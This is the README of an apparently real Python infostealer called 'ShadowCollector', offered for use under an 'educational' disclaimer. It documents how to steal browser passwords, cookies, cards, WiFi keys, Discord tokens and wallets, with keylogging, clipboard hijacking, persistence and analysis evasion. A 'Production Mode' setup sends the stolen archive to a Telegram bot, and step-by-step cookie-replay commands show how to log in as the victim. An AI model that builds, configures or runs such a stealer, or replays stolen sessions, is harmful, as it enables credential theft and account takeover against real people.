# ShadowCollector - Advanced Browser Credentials Extraction

![License](https://img.shields.io/badge/license-MIT-blue.svg)
![Python](https://img.shields.io/badge/python-3.8+-blue.svg)
![Platform](https://img.shields.io/badge/platform-Windows-blue.svg)
![Status](https://img.shields.io/badge/status-Active-green.svg)

A Python-based information stealer designed to demonstrate advanced browser credential extraction techniques. This project implements encryption/decryption methods used by real infostealers like Redline, Raccoon, and Vidar.

> **⚠️ WARNING**: This tool is for educational purposes only. Unauthorized access to computer systems is illegal. Only use in authorized security testing environments.

## 🎯 Features

### Browser Credential Extraction
- **Password Recovery**: Decrypts Chrome/Edge/Brave passwords using DPAPI + AES-256-GCM
- **Cookie Theft**: Extracts browser cookies with automatic categorization (high-value domains)
- **Credit Card Data**: Recovers encrypted credit card information
- **Autofill Mining**: Extracts personal data (addresses, emails, phone numbers)
- **Token Detection**: Identifies JWT, Bearer tokens, and API keys

### Supported Browsers
- Google Chrome
- Microsoft Edge
- Brave Browser
- Opera
- Vivaldi
- CentBrowser
- Comodo Dragon
- SRWare Iron

### Data Extraction Capabilities
- **System Information**: OS details, hardware, network info
- **WiFi Passwords**: Saved network credentials
- **Discord Data**: Token and account information
- **Screenshots**: Desktop capture
- **File Scanning**: Wallet detection, sensitive file search
- **Clipboard Monitoring**: Real-time clipboard capture & modification
- **VPN Detection**: Active VPN and proxy configuration

### Export Formats
- **Netscape Cookies**: Importable in browsers via extensions
- **JSON**: For programmatic analysis
- **ZIP Archive**: Compressed data package
- **Human-Readable**: Formatted summary files

## 🔧 Technical Details

### Cryptography
- **DPAPI**: Windows Data Protection API for master key decryption
- **AES-256-GCM**: Advanced Encryption Standard for credential decryption
- **Support**: Chrome v10, v11, v20 encryption formats

### Database Access
- **Smart Retry Logic**: Exponential backoff for locked databases
- **VSS Support**: Volume Shadow Copy fallback
- **Multi-Profile**: Extracts from all browser profiles simultaneously

### Performance
- Per-browser extraction: 3-15 seconds
- Total execution: ~30 seconds (all browsers)
- Data size: 20-150 KB per browser

## 📦 Installation

### Prerequisites
- Windows 10/11
- Python 3.8+
- Administrator privileges (optional but recommended)

### Setup

1. **Clone the repository**
```bash
git clone https://github.com/yourusername/shadowcollector.git
cd shadowcollector
```

2. **Create virtual environment**
```bash
python -m venv venv
venv\Scripts\activate
```

3. **Install dependencies**
```bash
pip install -r requirements.txt
```

4. **Configure**
```bash
cp .env.example .env
# Edit .env with your settings
```

## 🚀 Usage

### Testing Mode (No Telegram)
```bash
python main.py
```
- Extracts data to `output/ShadowCollector_*/`
- Does NOT send to Telegram
- Program terminates after completion

### Production Mode (With Telegram)
```bash
# Edit .env
SEND_TO_TELEGRAM=True
TELEGRAM_TOKEN=your_token
TELEGRAM_CHAT_ID=your_chat_id

# Run
python main.py
```
- Extracts data
- Sends compressed ZIP to Telegram
- Terminates after completion

### Configuration

See `.env` file for all options:

```env
# Telegram credentials
TELEGRAM_TOKEN=your_bot_token
TELEGRAM_CHAT_ID=your_chat_id

# Module control
GRAB_BROWSERS=True      # Browser credentials
GRAB_WIFI=True          # WiFi passwords
GRAB_DISCORD=True       # Discord tokens
TAKE_SCREENSHOT=True    # Desktop screenshot

# Execution control
RUN_ONCE=True           # Execute once and exit
SEND_TO_TELEGRAM=False  # Send data to Telegram

# Security
PERSISTENCE=False       # Add to startup (requires admin)
ENABLE_KEYLOGGER=False  # Keyboard monitoring
```

## 📂 Project Structure

```
shadowcollector/
├── main.py                      # Main entry point
├── config.py                    # Configuration management
├── utils.py                     # Utility functions
│
├── modules/
│   ├── credentials.py          # Advanced credential extraction
│   ├── browsers.py             # Browser detection & orchestration
│   ├── system.py               # System information gathering
│   ├── wifi.py                 # WiFi password extraction
│   ├── discord.py              # Discord token harvesting
│   ├── screenshot.py           # Desktop screenshot
│   ├── vpn.py                  # VPN detection
│   ├── clipper.py              # Clipboard monitoring
│   ├── crypto.py               # Cryptocurrency wallet detection
│   ├── gaming.py               # Gaming platform detection
│   ├── hardware.py             # Hardware information
│   ├── email.py                # Email client detection
│   ├── antianalysis.py         # Analysis evasion techniques
│   ├── keylogger.py            # Keyboard logging
│   └── filegrabber.py          # File searching
│
├── docs/
│   ├── PHASE1_IMPLEMENTATION.md  # Technical implementation details
│   ├── COOKIES_USAGE.md          # Cookie import & usage guide
│   ├── BROWSER_EXTRACTION_PLAN.md # Architecture & design
│   ├── INSTALLATION.md           # Setup instructions
│   ├── USAGE.md                  # Usage examples
│   └── TESTING.md                # Testing procedures
│
├── .env.example                # Configuration template
├── .gitignore                  # Git ignore rules
├── requirements.txt            # Python dependencies
└── README.md                   # This file
```

## 🍪 Working with Extracted Cookies

### Import Cookies in Browser

**Method 1: Using Extension (Recommended)**
1. Install [EditThisCookie](https://chrome.google.com/webstore) or [Cookie Editor](https://chrome.google.com/webstore)
2. Click extension > Import
3. Select `output/ShadowCollector_*/cookies_chrome.txt`
4. Cookies auto-import
5. Reload target website → Authenticated as victim

**Method 2: Command Line**
```bash
curl -b output/ShadowCollector_*/cookies_chrome.txt https://mail.google.com
```

**Method 3: Python**
```python
import requests

jar = requests.cookies.RequestsCookieJar()
jar.load('cookies_chrome.txt')

response = requests.get('https://google.com', cookies=jar)
print(response.status_code)  # 200 = authenticated
```

### Cookie Format

**Netscape Format** (`cookies_*.txt`)
```
# Netscape HTTP Cookie File
domain.com    TRUE    /    TRUE    13424908...    NAME    value...
```

**JSON Format** (`cookies_export.json`)
```json
{
  "Chrome": {
    "total": 260,
    "domains": {
      ".google.com": [
        {"name": "NID", "value": "...", "expires": 13424908...}
      ]
    }
  }
}
```

## 🔐 Security & Encryption

### DPAPI Decryption Flow
```
Chrome Local State → encrypted_key (base64)
    ↓ (Base64 decode)
DPAPI encrypted blob
    ↓ (Windows CryptUnprotectData)
AES-256 Master Key (32 bytes)
    ↓ (Used to decrypt all credentials)
Passwords, Cookies, Credit Cards
```

### AES-256-GCM Decryption
```
v20 [IV:12B] [Ciphertext] [TAG:16B]
    ↓
Extract IV, ciphertext, tag
    ↓
AESGCM(master_key).decrypt(iv, ciphertext+tag)
    ↓
Plaintext credential
```

## 📊 Output Files

Each execution generates:

```
output/ShadowCollector_20260521_230133/
├── full_data.json              # Complete JSON export
├── browsers_decoded.txt        # Human-readable summary
├── cookies_chrome.txt          # Chrome cookies (Netscape)
├── cookies_edge.txt            # Edge cookies (Netscape)
├── cookies_brave.txt           # Brave cookies (Netscape)
├── cookies_export.json         # All cookies (JSON)
├── screenshot.png              # Desktop screenshot
└── ShadowCollector_*.zip       # Compressed archive
```

## 🧪 Testing

### Test Mode
```bash
# No modules executed, fast verification
python main.py --test

# Verbose output
python main.py --test --verbose

# Dry-run (no file creation)
python main.py --dry-run
```

### Manual Testing
```bash
# Test browser detection
python -c "from modules.browsers import detect_installed_browsers; print(detect_installed_browsers())"

# Test credential extraction
python -c "from modules.credentials import get_cookies; print(get_cookies(r'C:\Users\...\AppData\Local\Google\Chrome\User Data'))"
```

## 📚 Documentation

- **[PHASE1_IMPLEMENTATION.md](docs/PHASE1_IMPLEMENTATION.md)** - Technical deep-dive into browser extraction
- **[COOKIES_USAGE.md](docs/COOKIES_USAGE.md)** - Complete guide to using extracted cookies
- **[BROWSER_EXTRACTION_PLAN.md](docs/BROWSER_EXTRACTION_PLAN.md)** - Architecture & design decisions
- **[INSTALLATION.md](docs/INSTALLATION.md)** - Detailed setup guide
- **[USAGE.md](docs/USAGE.md)** - Usage examples and scenarios
- **[TESTING.md](docs/TESTING.md)** - Testing procedures

## 🔍 Comparison with Real Infostealers

| Feature | Redline | Raccoon | Vidar | ShadowCollector |
|---------|---------|---------|-------|-----------------|
| DPAPI Decrypt | ✓ | ✓ | ✓ | ✓ |
| AES-256-GCM | ✓ | ✓ | ✓ | ✓ |
| Retry Logic | ✓ | Limited | ✓ | ✓ |
| VSS Support | ✗ | ✓ | ✗ | Partial |
| Token Extraction | Limited | Limited | ✓ | ✓ |
| Domain Filtering | ✗ | ✗ | ✗ | ✓ |
| Multi-Profile | ✓ | ✓ | ✓ | ✓ |

## 🎓 Educational Value

This project demonstrates:
- **Windows API Usage**: DPAPI via ctypes
- **Cryptography**: AES-256-GCM implementation
- **SQLite Database Access**: Under locking conditions
- **Python Best Practices**: Error handling, type hints, documentation
- **Real-World Threat Simulation**: Based on actual malware techniques

## ⚖️ Legal Notice

**This tool is for educational and authorized security testing only.**

Unauthorized access to computer systems violates:
- Computer Fraud and Abuse Act (CFAA) - United States
- Computer Misuse Act - United Kingdom
- General Data Protection Regulation (GDPR) - EU
- Computer Protection Act - Most countries

Only use in:
- Authorized penetration testing engagements
- Your own systems
- Controlled lab environments
- Security research with proper approvals

Misuse can result in:
- Criminal prosecution
- Civil liability
- Imprisonment
- Substantial fines

## 📄 License

MIT License - See LICENSE file for details

## 👨‍💻 Author

Created as an educational project demonstrating real-world threat techniques.

## 🤝 Contributing

This is an educational repository. For improvements:
1. Fork the repository
2. Create a feature branch
3. Submit pull request with documentation

## 📞 Support

For issues, questions, or contributions:
- Open GitHub issues for bugs
- Review documentation for questions
- Check existing issues before creating new ones

## ⚠️ Disclaimer

This project is provided as-is for educational purposes. The author is not responsible for:
- Unauthorized access or misuse
- Damage caused by improper usage
- Legal consequences of misuse
- Any damages whatsoever

**Use responsibly. Use legally. Use ethically.**

---

**Status**: Active Development (Phase 1 Complete)
**Last Updated**: May 21, 2026
**Version**: 1.0.0
